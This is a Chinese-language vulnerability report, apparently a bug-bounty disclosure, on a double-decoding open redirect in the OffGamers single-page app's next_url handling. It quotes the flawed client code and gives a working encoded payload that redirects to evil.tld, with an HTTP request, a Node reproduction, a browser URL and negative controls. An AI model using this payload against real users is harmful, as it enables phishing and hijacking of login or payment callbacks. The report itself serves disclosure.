# OffGamers SPA `?next_url=` 二次解码开放重定向

## 1. 漏洞代码（线上 bundle 原文，offgamers-vue-app.js）

```js
C = (e, t) => {
  try {
    const n = new URL(e);
    if ("https:" !== n.protocol ||
        ![... "www.g2g.com,g2g.com,support.g2g.com,docs.g2g.com,www.gamertory.com,hydron.holdings,account.offgamers.com,www.offgamers.com".split(","),
          window.location.hostname].includes(n.hostname))
      return t({ name: "error-404" });          // ← 第一次校验：看 hostname
    const r = new URL(decodeURIComponent(e)).href;  // ← 第二次：再解码一次，未复检 host
    return window.location.href = r;                // ← 直接赋值
  } catch (n) { return t({ name: "error-404" }) }
}
```

调用点：`router.beforeEach` → `onAppInit` → `if (t.query.next_url) return C(t.query.next_url, r)`。
`parseQuery` 已经对 query 值做过**一次** `decodeURIComponent`，因此传进 `C()` 的已经是单层解码后的字符串。

## 2. 差异点

| 阶段 | 输入 | new URL(input).hostname |
|---|---|---|
| 白名单校验 | `https://evil.tld%2f@www.offgamers.com/` | `www.offgamers.com`（%2f 在 userinfo 里，不是分隔符）✅ 命中白名单 |
| 实际跳转 | `decodeURIComponent(...)` = `https://evil.tld/@www.offgamers.com/` | 浏览器解析为 host = `evil.tld`，路径 `/@www.offgamers.com/` ❌ 外域 |

即：同一个字符串被用两种解析结果判定，校验用的解析与执行用的解析不一致（URL parser differential）。

## 3. 复现

### 3.1 请求（确认不被 Akamai 拦、SPA 正常加载）

```http
GET /?next_url=https%3A%2F%2Fevil.tld%252f%40www.offgamers.com%2F HTTP/2
Host: www.offgamers.com
User-Agent: <browser UA>
```

响应：`HTTP/2 200`，`content-length: 10446`，`content-type: text/html`，响应体为 SPA 壳，含
`https://static.offgamers.com/OffGamers/assetsvue20261029110323/js/offgamers-vue-app.js`。

### 3.2 函数级复刻（node v20+，用于无浏览器时取证）

```js
// 与 bundle 中 C() 完全一致
const C = (e, t) => {
  try {
    const n = new URL(e);
    const wl = "www.g2g.com,g2g.com,support.g2g.com,docs.g2g.com,www.gamertory.com,hydron.holdings,account.offgamers.com,www.offgamers.com".split(",");
    if (n.protocol !== "https:" || !wl.includes(n.hostname)) {
      return console.log(JSON.stringify({ result: "404-BLOCKED", first_host: n.hostname }));
    }
    const r = new URL(decodeURIComponent(e)).href;
    console.log(JSON.stringify({ result: "REDIRECT", first_host: n.hostname, redirect_to: r }));
  } catch (err) {
    console.log(JSON.stringify({ result: "EXCEPTION", err: String(err) }));
  }
};

// 攻击载荷（注意：这是 parseQuery 单次解码之后、C() 收到的形态）
C("https://evil.tld%2f@www.offgamers.com/");
```

输出：

```json
{"result":"REDIRECT","first_host":"www.offgamers.com","redirect_to":"https://evil.tld/@www.offgamers.com/"}
```

### 3.3 浏览器

打开
`https://www.offgamers.com/?next_url=https%3A%2F%2Fevil.tld%252f%40www.offgamers.com%2F`
路由守卫执行后 `window.location.href` 变为 `https://evil.tld/@www.offgamers.com/`，顶层导航离开原站。

## 4. 阴性对照（用于排除误判）

| 载荷 | 结果 | 说明 |
|---|---|---|
| `?next_url=https://evil.tld`（单编码） | 落 `error-404` | 第一次 `new URL` 就解析出 evil.tld，被白名单拦 |
| `/site/index?next_url=<任意>` | `Location: https://www.offgamers.com` | 服务端路径，与 SPA 无关，恒规范化 |
| `/site/error?next_url=<任意>` | 同上 | 同上 |

## 5. 影响

外部域开放重定向（钓鱼落地、OAuth/支付回跳劫持、凭据收集页）。严重度按单体开放重定向记 medium；若同一 `next_url` 被登录/找回密码等流程复用，可升级为凭据窃取链。